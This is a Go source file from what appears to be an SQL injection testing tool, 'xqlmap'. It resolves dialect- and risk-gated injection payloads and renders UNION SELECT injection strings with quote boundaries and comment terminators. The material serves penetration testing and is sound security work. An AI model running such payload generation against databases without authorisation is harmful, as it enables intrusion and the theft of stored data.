// Package payload turns the Rust payload grammar into concrete, request-ready
// strings for a given injection point, DBMS and risk level.
//
// This replaces the hard-coded payload slices that used to live in the detect
// package: one source of truth, gated by risk, dialect aware.
package payload

import (
	"fmt"
	"strings"

	"github.com/xqlmap/xqlmap/internal/kernel"
)

// Set is the resolved payload list for one run.
type Set struct {
	DBMS     string
	Payloads []kernel.GeneratedPayload
}

// Build asks the Rust grammar for every payload for this DBMS/risk.
func Build(dbms string, risk, delaySecs int) (*Set, error) {
	if dbms == "" {
		dbms = "mysql"
	}
	if risk < 1 {
		risk = 1
	}
	if delaySecs <= 0 {
		delaySecs = 5
	}
	list, err := kernel.SQLPayloads(dbms, risk, delaySecs)
	if err != nil {
		return nil, err
	}
	return &Set{DBMS: dbms, Payloads: list}, nil
}

// For renders the payloads of one family against an original value.
// `columns` is used for UNION payloads ({n} → NULL,NULL,...).
func (s *Set) For(family, value string, columns int) []kernel.GeneratedPayload {
	if s == nil {
		return nil
	}
	var out []kernel.GeneratedPayload
	for _, p := range s.Payloads {
		if !strings.EqualFold(p.Family, family) {
			continue
		}
		if p.NeedsColumns && columns <= 0 {
			continue
		}
		r := p
		r.SQL = render(p.SQL, value, columns)
		out = append(out, r)
	}
	return out
}

// render substitutes {v} (original value) and {n} (column list).
func render(tpl, value string, columns int) string {
	s := strings.ReplaceAll(tpl, "{v}", value)
	if columns > 0 {
		nulls := make([]string, columns)
		for i := range nulls {
			nulls[i] = "NULL"
		}
		s = strings.ReplaceAll(s, "{n}", strings.Join(nulls, ","))
	}
	return s
}

// Union renders a UNION payload that carries a marker in column `idx`, in a
// single-quoted context. Prefer UnionBoundary: a numeric parameter needs no
// quote, and forcing one (`1' UNION ...`) is a syntax error that used to make
// UNION detection report a false negative on every numeric injection point.
func Union(value string, columns int, idx int, marker string) string {
	return UnionBoundary(value, TagFor("single-quote"), columns, idx, marker)
}

// UnionBoundary renders a UNION payload for an explicit boundary.
func UnionBoundary(value string, b Boundary, columns int, idx int, marker string) string {
	cols := make([]string, columns)
	for i := range cols {
		if i == idx {
			cols[i] = "'" + marker + "'"
		} else {
			cols[i] = "NULL"
		}
	}
	return fmt.Sprintf("%s%s%s UNION SELECT %s%s",
		value, b.Prefix, b.Suffix, strings.Join(cols, ","), b.CommentOrDefault())
}

// Families returns the available families in a stable order.
func (s *Set) Families() []string {
	if s == nil {
		return nil
	}
	seen := map[string]bool{}
	var out []string
	for _, p := range s.Payloads {
		if !seen[p.Family] {
			seen[p.Family] = true
			out = append(out, p.Family)
		}
	}
	return out
}

// Count reports how many payloads are available per family.
func (s *Set) Count() map[string]int {
	m := map[string]int{}
	if s == nil {
		return m
	}
	for _, p := range s.Payloads {
		m[p.Family]++
	}
	return m
}
